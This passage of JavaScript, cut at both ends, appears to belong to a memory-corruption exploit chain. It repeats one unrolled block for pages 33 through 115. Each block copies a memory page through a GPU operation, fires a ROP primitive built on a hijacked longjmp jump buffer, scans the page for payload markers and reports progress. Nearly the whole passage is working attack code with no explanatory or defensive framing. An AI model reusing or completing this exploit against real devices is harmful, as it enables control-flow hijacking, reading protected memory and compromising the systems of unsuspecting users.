      if (ss.pays > 0) p12fdPayPages.push(33);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(34), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[34] = ss;
      if (ss.pays > 0) p12fdPayPages.push(34);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(35), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[35] = ss;
      if (ss.pays > 0) p12fdPayPages.push(35);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(36), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[36] = ss;
      if (ss.pays > 0) p12fdPayPages.push(36);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(37), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[37] = ss;
      if (ss.pays > 0) p12fdPayPages.push(37);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(38), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[38] = ss;
      if (ss.pays > 0) p12fdPayPages.push(38);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(39), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[39] = ss;
      if (ss.pays > 0) p12fdPayPages.push(39);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(40), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[40] = ss;
      if (ss.pays > 0) p12fdPayPages.push(40);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(41), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[41] = ss;
      if (ss.pays > 0) p12fdPayPages.push(41);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(42), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[42] = ss;
      if (ss.pays > 0) p12fdPayPages.push(42);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(43), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[43] = ss;
      if (ss.pays > 0) p12fdPayPages.push(43);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(44), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[44] = ss;
      if (ss.pays > 0) p12fdPayPages.push(44);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(45), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[45] = ss;
      if (ss.pays > 0) p12fdPayPages.push(45);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(46), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[46] = ss;
      if (ss.pays > 0) p12fdPayPages.push(46);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(47), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[47] = ss;
      if (ss.pays > 0) p12fdPayPages.push(47);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(48), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[48] = ss;
      if (ss.pays > 0) p12fdPayPages.push(48);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(49), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[49] = ss;
      if (ss.pays > 0) p12fdPayPages.push(49);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(50), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[50] = ss;
      if (ss.pays > 0) p12fdPayPages.push(50);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(51), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[51] = ss;
      if (ss.pays > 0) p12fdPayPages.push(51);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(52), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[52] = ss;
      if (ss.pays > 0) p12fdPayPages.push(52);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(53), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[53] = ss;
      if (ss.pays > 0) p12fdPayPages.push(53);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(54), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[54] = ss;
      if (ss.pays > 0) p12fdPayPages.push(54);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(55), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[55] = ss;
      if (ss.pays > 0) p12fdPayPages.push(55);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(56), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[56] = ss;
      if (ss.pays > 0) p12fdPayPages.push(56);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(57), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[57] = ss;
      if (ss.pays > 0) p12fdPayPages.push(57);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(58), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[58] = ss;
      if (ss.pays > 0) p12fdPayPages.push(58);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(59), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[59] = ss;
      if (ss.pays > 0) p12fdPayPages.push(59);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(60), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[60] = ss;
      if (ss.pays > 0) p12fdPayPages.push(60);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(61), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[61] = ss;
      if (ss.pays > 0) p12fdPayPages.push(61);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(62), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[62] = ss;
      if (ss.pays > 0) p12fdPayPages.push(62);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(63), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[63] = ss;
      if (ss.pays > 0) p12fdPayPages.push(63);
      probePost('p12fd-scan-progress', 'p=63|payPages=' + p12fdPayPages.length);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(64), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[64] = ss;
      if (ss.pays > 0) p12fdPayPages.push(64);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(65), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[65] = ss;
      if (ss.pays > 0) p12fdPayPages.push(65);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(66), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[66] = ss;
      if (ss.pays > 0) p12fdPayPages.push(66);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(67), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[67] = ss;
      if (ss.pays > 0) p12fdPayPages.push(67);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(68), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[68] = ss;
      if (ss.pays > 0) p12fdPayPages.push(68);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(69), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[69] = ss;
      if (ss.pays > 0) p12fdPayPages.push(69);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(70), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[70] = ss;
      if (ss.pays > 0) p12fdPayPages.push(70);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(71), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[71] = ss;
      if (ss.pays > 0) p12fdPayPages.push(71);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(72), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[72] = ss;
      if (ss.pays > 0) p12fdPayPages.push(72);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(73), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[73] = ss;
      if (ss.pays > 0) p12fdPayPages.push(73);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(74), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[74] = ss;
      if (ss.pays > 0) p12fdPayPages.push(74);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(75), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[75] = ss;
      if (ss.pays > 0) p12fdPayPages.push(75);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(76), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[76] = ss;
      if (ss.pays > 0) p12fdPayPages.push(76);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(77), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[77] = ss;
      if (ss.pays > 0) p12fdPayPages.push(77);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(78), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[78] = ss;
      if (ss.pays > 0) p12fdPayPages.push(78);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(79), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[79] = ss;
      if (ss.pays > 0) p12fdPayPages.push(79);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(80), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[80] = ss;
      if (ss.pays > 0) p12fdPayPages.push(80);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(81), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[81] = ss;
      if (ss.pays > 0) p12fdPayPages.push(81);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(82), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[82] = ss;
      if (ss.pays > 0) p12fdPayPages.push(82);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(83), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[83] = ss;
      if (ss.pays > 0) p12fdPayPages.push(83);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(84), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[84] = ss;
      if (ss.pays > 0) p12fdPayPages.push(84);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(85), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[85] = ss;
      if (ss.pays > 0) p12fdPayPages.push(85);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(86), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[86] = ss;
      if (ss.pays > 0) p12fdPayPages.push(86);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(87), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[87] = ss;
      if (ss.pays > 0) p12fdPayPages.push(87);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(88), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[88] = ss;
      if (ss.pays > 0) p12fdPayPages.push(88);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(89), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[89] = ss;
      if (ss.pays > 0) p12fdPayPages.push(89);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(90), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[90] = ss;
      if (ss.pays > 0) p12fdPayPages.push(90);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(91), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[91] = ss;
      if (ss.pays > 0) p12fdPayPages.push(91);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(92), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[92] = ss;
      if (ss.pays > 0) p12fdPayPages.push(92);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(93), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[93] = ss;
      if (ss.pays > 0) p12fdPayPages.push(93);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(94), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[94] = ss;
      if (ss.pays > 0) p12fdPayPages.push(94);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(95), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[95] = ss;
      if (ss.pays > 0) p12fdPayPages.push(95);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(96), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[96] = ss;
      if (ss.pays > 0) p12fdPayPages.push(96);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(97), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[97] = ss;
      if (ss.pays > 0) p12fdPayPages.push(97);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(98), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[98] = ss;
      if (ss.pays > 0) p12fdPayPages.push(98);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(99), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[99] = ss;
      if (ss.pays > 0) p12fdPayPages.push(99);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(100), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[100] = ss;
      if (ss.pays > 0) p12fdPayPages.push(100);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(101), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[101] = ss;
      if (ss.pays > 0) p12fdPayPages.push(101);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(102), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[102] = ss;
      if (ss.pays > 0) p12fdPayPages.push(102);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(103), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[103] = ss;
      if (ss.pays > 0) p12fdPayPages.push(103);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(104), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[104] = ss;
      if (ss.pays > 0) p12fdPayPages.push(104);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(105), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[105] = ss;
      if (ss.pays > 0) p12fdPayPages.push(105);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(106), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[106] = ss;
      if (ss.pays > 0) p12fdPayPages.push(106);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(107), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[107] = ss;
      if (ss.pays > 0) p12fdPayPages.push(107);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(108), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[108] = ss;
      if (ss.pays > 0) p12fdPayPages.push(108);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(109), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[109] = ss;
      if (ss.pays > 0) p12fdPayPages.push(109);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(110), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[110] = ss;
      if (ss.pays > 0) p12fdPayPages.push(110);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(111), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[111] = ss;
      if (ss.pays > 0) p12fdPayPages.push(111);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(112), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[112] = ss;
      if (ss.pays > 0) p12fdPayPages.push(112);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(113), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[113] = ss;
      if (ss.pays > 0) p12fdPayPages.push(113);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(114), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[114] = ss;
      if (ss.pays > 0) p12fdPayPages.push(114);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(115), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[115] = ss;
      if (ss.pays > 0) p12fdPayPages.push(115);
    }
    {
